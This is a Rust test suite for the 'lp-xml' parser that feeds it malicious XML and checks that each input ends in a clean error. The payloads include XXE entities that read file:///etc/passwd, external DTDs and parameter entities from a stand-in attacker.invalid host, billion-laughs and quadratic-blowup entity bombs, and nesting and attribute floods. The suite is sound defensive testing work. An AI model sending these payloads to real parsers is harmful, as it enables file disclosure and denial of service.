//! Malicious-input suite for `lp-xml` (NFR-020, `THREAT_MODEL.md` SR-029, ADR-0004).
//!
//! Every payload is an inline string. Each must end in a clean error: never a panic, a hang,
//! a network or file access, or unbounded memory use.
#![allow(
    clippy::expect_used,
    clippy::unwrap_used,
    clippy::panic,
    reason = "test code"
)]

use std::fmt::Write as _;

use lp_xml::{EventKind, Limits, LineIndex, XmlError, XmlEvent, XmlReader};

/// Reads the whole input and returns all events or the first error.
fn read_all(input: &[u8], limits: Limits) -> Result<Vec<XmlEvent>, XmlError> {
    let mut reader = XmlReader::new(input, limits)?;
    let mut events = Vec::new();
    while let Some(event) = reader.next_event()? {
        events.push(event);
    }
    Ok(events)
}

fn read_default(input: &str) -> Result<Vec<XmlEvent>, XmlError> {
    read_all(input.as_bytes(), Limits::default())
}

fn kinds(input: &str) -> Vec<EventKind> {
    read_default(input)
        .expect("valid input")
        .into_iter()
        .map(|e| e.kind)
        .collect()
}

// --- XXE and DTD-based attacks: rejected at the DOCTYPE, before any entity is seen ---------

#[test]
fn xxe_external_entity_file_is_rejected() {
    let payload = r#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<foo>&xxe;</foo>"#;
    let err = read_default(payload).unwrap_err();
    assert!(matches!(err, XmlError::DoctypeNotAllowed { .. }), "{err:?}");
    let offset = err.offset().unwrap();
    assert_eq!(
        &payload[usize::try_from(offset).unwrap()..][..9],
        "<!DOCTYPE"
    );
    let pos = LineIndex::new(payload.as_bytes()).line_col(offset);
    assert_eq!((pos.line, pos.column), (2, 1));
}

#[test]
fn xxe_external_entity_url_is_rejected() {
    let payload =
        r#"<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://attacker.invalid/x"> ]><foo>&xxe;</foo>"#;
    assert!(matches!(
        read_default(payload),
        Err(XmlError::DoctypeNotAllowed { .. })
    ));
}

#[test]
fn xxe_parameter_entity_is_rejected() {
    let payload = r#"<!DOCTYPE foo [
  <!ENTITY % ext SYSTEM "http://attacker.invalid/evil.dtd">
  %ext;
]>
<foo/>"#;
    assert!(matches!(
        read_default(payload),
        Err(XmlError::DoctypeNotAllowed { .. })
    ));
}

#[test]
fn external_dtd_is_rejected() {
    let payload = r#"<?xml version="1.0"?><!DOCTYPE Document SYSTEM "http://attacker.invalid/a.dtd"><Document/>"#;
    assert!(matches!(
        read_default(payload),
        Err(XmlError::DoctypeNotAllowed { .. })
    ));
}

#[test]
fn billion_laughs_is_rejected() {
    let payload = r#"<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ELEMENT lolz (#PCDATA)>
 <!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol2 "&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
 <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
 <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
 <!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">
 <!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">
 <!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">
 <!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
]>
<lolz>&lol9;</lolz>"#;
    assert!(matches!(
        read_default(payload),
        Err(XmlError::DoctypeNotAllowed { .. })
    ));
}

#[test]
fn quadratic_blowup_is_rejected() {
    let big = "A".repeat(50_000);
    let refs = "&a;".repeat(50_000);
    let payload = format!(r#"<!DOCTYPE kaboom [<!ENTITY a "{big}">]><kaboom>{refs}</kaboom>"#);
    assert!(matches!(
        read_default(&payload),
        Err(XmlError::DoctypeNotAllowed { .. })
    ));
}

#[test]
fn doctype_after_content_is_still_rejected() {
    // Not well-formed anyway; it must still fail closed and never be processed.
    let payload = r#"<a/><!DOCTYPE a [<!ENTITY x "y">]>"#;
    assert!(read_default(payload).is_err());
}

// --- Entities without a DTD -------------------------------------------------------------

#[test]
fn undeclared_entity_in_text_is_rejected() {
    let err = read_default("<foo>&xxe;</foo>").unwrap_err();
    assert_eq!(
        err,
        XmlError::EntityNotAllowed {
            offset: 5,
            name: "xxe".into()
        }
    );
}

#[test]
fn undeclared_entity_in_attribute_is_rejected() {
    let err = read_default(r#"<foo bar="&xxe;"/>"#).unwrap_err();
    assert!(
        matches!(err, XmlError::EntityNotAllowed { ref name, .. } if name == "xxe"),
        "{err:?}"
    );
}

#[test]
fn html_entities_are_not_predefined_in_xml() {
    assert!(matches!(
        read_default("<a>&nbsp;</a>"),
        Err(XmlError::EntityNotAllowed { .. })
    ));
}

#[test]
fn overlong_entity_names_are_truncated_in_errors() {
    let name = "x".repeat(10_000);
    let err = read_default(&format!("<a>&{name};</a>")).unwrap_err();
    let XmlError::EntityNotAllowed { name: echoed, .. } = err else {
        panic!("{err:?}")
    };
    assert!(echoed.chars().count() <= 65);
}

#[test]
fn predefined_entities_and_char_refs_are_resolved() {
    let events =
        kinds(r#"<a v="&lt;&gt;&amp;&apos;&quot;&#65;&#x42;">&lt;x&gt; &#x10FFFF;&#67;</a>"#);
    let EventKind::Start(el) = &events[0] else {
        panic!("{events:?}")
    };
    assert_eq!(el.attr("v"), Some(r#"<>&'"AB"#));
    assert_eq!(events[1], EventKind::Text("<x> \u{10FFFF}C".into()));
}

#[test]
fn illegal_char_refs_are_rejected() {
    for payload in [
        "<a>&#0;</a>",
        "<a>&#xD800;</a>",
        "<a>&#x110000;</a>",
        "<a>&#1;</a>",
    ] {
        assert!(
            matches!(read_default(payload), Err(XmlError::InvalidCharRef { .. })),
            "{payload}"
        );
    }
}

// --- Nesting, element and attribute floods ----------------------------------------------

#[test]
fn deep_nesting_is_rejected_at_the_depth_limit() {
    let depth = 300;
    let payload = format!("{}{}", "<a>".repeat(depth), "</a>".repeat(depth));
    let err = read_default(&payload).unwrap_err();
    assert_eq!(
        err,
        XmlError::DepthLimitExceeded {
            offset: 256 * 3,
            limit: 256
        }
    );
}

#[test]
fn very_deep_nesting_does_not_overflow_the_stack() {
    let depth = 1_000_000;
    let payload = "<a>".repeat(depth);
    assert!(matches!(
        read_default(&payload),
        Err(XmlError::DepthLimitExceeded { .. })
    ));
}

#[test]
fn nesting_up_to_the_limit_is_accepted() {
    let payload = format!("{}{}", "<a>".repeat(256), "</a>".repeat(256));
    assert_eq!(read_default(&payload).unwrap().len(), 512);
}

#[test]
fn element_flood_is_rejected() {
    let payload = format!("<r>{}</r>", "<e/>".repeat(1_000));
    let limits = Limits::default().with_max_elements(100);
    assert_eq!(
        read_all(payload.as_bytes(), limits).unwrap_err(),
        XmlError::ElementLimitExceeded {
            offset: 3 + 99 * 4,
            limit: 100
        }
    );
}

#[test]
fn attribute_flood_is_rejected() {
    let attrs = (0..300).fold(String::new(), |mut acc, i| {
        let _ = write!(acc, " a{i}=\"x\"");
        acc
    });
    let payload = format!("<r{attrs}/>");
    assert_eq!(
        read_default(&payload).unwrap_err(),
        XmlError::AttributeLimitExceeded {
            offset: 0,
            limit: 256
        }
    );
}

#[test]
fn duplicate_attributes_are_rejected() {
    assert!(matches!(
        read_default(r#"<r a="1" a="2"/>"#),
        Err(XmlError::Malformed { .. })
    ));
}

#[test]
fn huge_attribute_value_is_rejected() {
    let payload = format!(r#"<r a="{}"/>"#, "x".repeat(5_000));
    let limits = Limits::default().with_max_attr_value_bytes(4_096);
    assert_eq!(
        read_all(payload.as_bytes(), limits).unwrap_err(),
        XmlError::AttributeValueTooLong {
            offset: 0,
            limit: 4_096
        }
    );
}

#[test]
fn huge_text_node_is_rejected() {
    let payload = format!("<r>{}</r>", "x".repeat(5_000));
    let limits = Limits::default().with_max_text_bytes(4_096);
    assert_eq!(
        read_all(payload.as_bytes(), limits).unwrap_err(),
        XmlError::TextTooLong {
            offset: 3,
            limit: 4_096
        }
    );
}

#[test]
fn text_limit_applies_after_merging_references_and_cdata() {
    let payload = format!(
        "<r>{}<![CDATA[{}]]>&amp;</r>",
        "x".repeat(2_000),
        "y".repeat(2_000)
    );
    let limits = Limits::default().with_max_text_bytes(4_000);
    assert!(matches!(
        read_all(payload.as_bytes(), limits),
        Err(XmlError::TextTooLong { offset: 3, .. })
    ));
}

#[test]
fn oversized_input_is_rejected_before_parsing() {
    let payload = format!("<r>{}</r>", "x".repeat(2_000));
    let limits = Limits::default().with_max_input_bytes(1_024);
    assert_eq!(
        read_all(payload.as_bytes(), limits).unwrap_err(),
        XmlError::InputTooLarge {
            size: 2_007,
            limit: 1_024
        }
    );
}

// --- Encoding, characters and namespaces ----------------------------------------------------

#[test]
fn invalid_utf8_is_rejected_with_offset() {
    let payload = b"<a>ok\xFF\xFE</a>";
    assert_eq!(
        read_all(payload, Limits::default()).unwrap_err(),
        XmlError::InvalidUtf8 { offset: 5 }
    );
}

#[test]
fn bom_is_accepted_and_offsets_refer_to_the_original_input() {
    let payload = b"\xEF\xBB\xBF<a>t</a>";
    let events = read_all(payload, Limits::default()).unwrap();
    assert_eq!(events[0].offset, 3);
    assert_eq!(
        events[1],
        XmlEvent {
            offset: 6,
            kind: EventKind::Text("t".into())
        }
    );
}

#[test]
fn non_utf8_encoding_declaration_is_rejected() {
    let payload = r#"<?xml version="1.0" encoding="ISO-8859-1"?><a/>"#;
    assert!(matches!(
        read_default(payload),
        Err(XmlError::UnsupportedEncoding { .. })
    ));
    let payload = r#"<?xml version="1.0" encoding="utf-8"?><a/>"#;
    assert!(read_default(payload).is_ok());
}

#[test]
fn xml_1_1_is_rejected() {
    let payload = r#"<?xml version="1.1"?><a/>"#;
    assert!(matches!(
        read_default(payload),
        Err(XmlError::UnsupportedVersion { .. })
    ));
}

#[test]
fn control_characters_are_rejected() {
    assert!(matches!(
        read_default("<a>\u{1}</a>"),
        Err(XmlError::InvalidChar { code: 1, .. })
    ));
    assert!(matches!(
        read_default("<a b=\"\u{1b}\"/>"),
        Err(XmlError::InvalidChar { .. })
    ));
}

#[test]
fn corrupted_namespace_uri_is_rejected() {
    // research/08 edge case 3: a namespace URI wrapped across lines.
    let payload =
        "<Document xmlns=\"http://www.siemens.com/automation/Openness/SW/\n  Interface/v5\"/>";
    assert!(matches!(
        read_default(payload),
        Err(XmlError::CorruptedNamespace { .. })
    ));
    let payload = "<x:a xmlns:x=\"urn:a b\"/>";
    assert!(matches!(
        read_default(payload),
        Err(XmlError::CorruptedNamespace { .. })
    ));
    // An empty default namespace is a legal undeclaration.
    assert!(read_default("<a xmlns=\"\"/>").is_ok());
}

// --- Well-formedness ---------------------------------------------------------------------

#[test]
fn mismatched_end_tag_is_rejected() {
    assert!(matches!(
        read_default("<a><b></a></b>"),
        Err(XmlError::Malformed { .. })
    ));
}

#[test]
fn unclosed_element_is_rejected() {
    assert!(matches!(
        read_default("<a><b></b>"),
        Err(XmlError::Malformed { .. })
    ));
}

#[test]
fn empty_input_is_rejected() {
    assert!(matches!(read_default(""), Err(XmlError::Malformed { .. })));
    assert!(matches!(
        read_default("  \n"),
        Err(XmlError::Malformed { .. })
    ));
}

#[test]
fn multiple_roots_and_stray_text_are_rejected() {
    assert!(matches!(
        read_default("<a/><b/>"),
        Err(XmlError::Malformed { .. })
    ));
    assert!(matches!(
        read_default("<a/>trailing"),
        Err(XmlError::Malformed { .. })
    ));
    assert!(matches!(
        read_default("leading<a/>"),
        Err(XmlError::Malformed { .. })
    ));
    assert!(matches!(
        read_default("<a/>&amp;"),
        Err(XmlError::Malformed { .. })
    ));
}

#[test]
fn reader_stays_failed_after_an_error() {
    let mut reader = XmlReader::new(b"<a>&xxe;</a>", Limits::default()).unwrap();
    assert!(reader.next_event().is_ok());
    assert!(reader.next_event().is_err());
    assert_eq!(reader.next_event(), Ok(None));
}

// --- Normal documents ---------------------------------------------------------------------

#[test]
fn simaticml_like_document_reads_with_positions() {
    let doc = r#"<?xml version="1.0" encoding="utf-8"?>
<Document>
  <!-- comment is skipped -->
  <SW.Blocks.FC ID="0">
    <AttributeList><Name>Main</Name></AttributeList>
    <Code><![CDATA[a := b;]]></Code>
  </SW.Blocks.FC>
</Document>
"#;
    let events = read_default(doc).unwrap();
    let names: Vec<String> = events
        .iter()
        .filter_map(|e| match &e.kind {
            EventKind::Start(el) => Some(el.name.clone()),
            _ => None,
        })
        .collect();
    assert_eq!(
        names,
        ["Document", "SW.Blocks.FC", "AttributeList", "Name", "Code"]
    );
    let fc = events
        .iter()
        .find(|e| matches!(&e.kind, EventKind::Start(el) if el.name == "SW.Blocks.FC"))
        .unwrap();
    let pos = LineIndex::new(doc.as_bytes()).line_col(fc.offset);
    assert_eq!((pos.line, pos.column), (4, 3));
    assert!(
        events
            .iter()
            .any(|e| e.kind == EventKind::Text("a := b;".into()))
    );
    assert!(
        events
            .iter()
            .any(|e| e.kind == EventKind::Text("Main".into()))
    );
}

#[test]
fn line_endings_are_normalised_in_text() {
    assert_eq!(
        kinds("<a>x\r\ny\rz</a>")[1],
        EventKind::Text("x\ny\nz".into())
    );
}

#[test]
fn pull_helpers_work() {
    let mut reader = XmlReader::new(
        b"<Root>\n  <Skip><Deep><Er/></Deep></Skip>\n  <Want k=\"v\"/></Root>",
        Limits::default(),
    )
    .unwrap();
    reader.expect_start("Root").unwrap();
    reader.expect_start("Skip").unwrap();
    reader.skip_element().unwrap();
    assert_eq!(reader.depth(), 1);
    let want = reader.expect_start("Want").unwrap();
    assert_eq!(want.attr("k"), Some("v"));
    let err = reader.expect_start("Nope").unwrap_err();
    assert!(
        matches!(err, XmlError::Unexpected { ref found, .. } if found == "</Want>"),
        "{err:?}"
    );
}

/// Regression: skipping an element whose last child content is text must also consume its
/// end tag. Text is reported before the end tag (held back as a pending event), so a skip
/// that stopped on the depth change alone left `</Skip>` for the caller.
#[test]
fn skip_element_consumes_end_tag_after_text() {
    for input in [
        &b"<Root><Skip>text</Skip><Want/></Root>"[..],
        b"<Root><Skip a=\"1\"><In>t</In>tail</Skip><Want/></Root>",
        b"<Root>\n  <Skip/>\n  <Want/>\n</Root>",
        b"<Root><Skip/><Want/></Root>",
    ] {
        let mut reader = XmlReader::new(input, Limits::default()).unwrap();
        reader.expect_start("Root").unwrap();
        reader.expect_start("Skip").unwrap();
        reader.skip_element().unwrap();
        assert_eq!(reader.depth(), 1, "{}", String::from_utf8_lossy(input));
        reader
            .expect_start("Want")
            .unwrap_or_else(|e| panic!("{}: {e:?}", String::from_utf8_lossy(input)));
    }
}
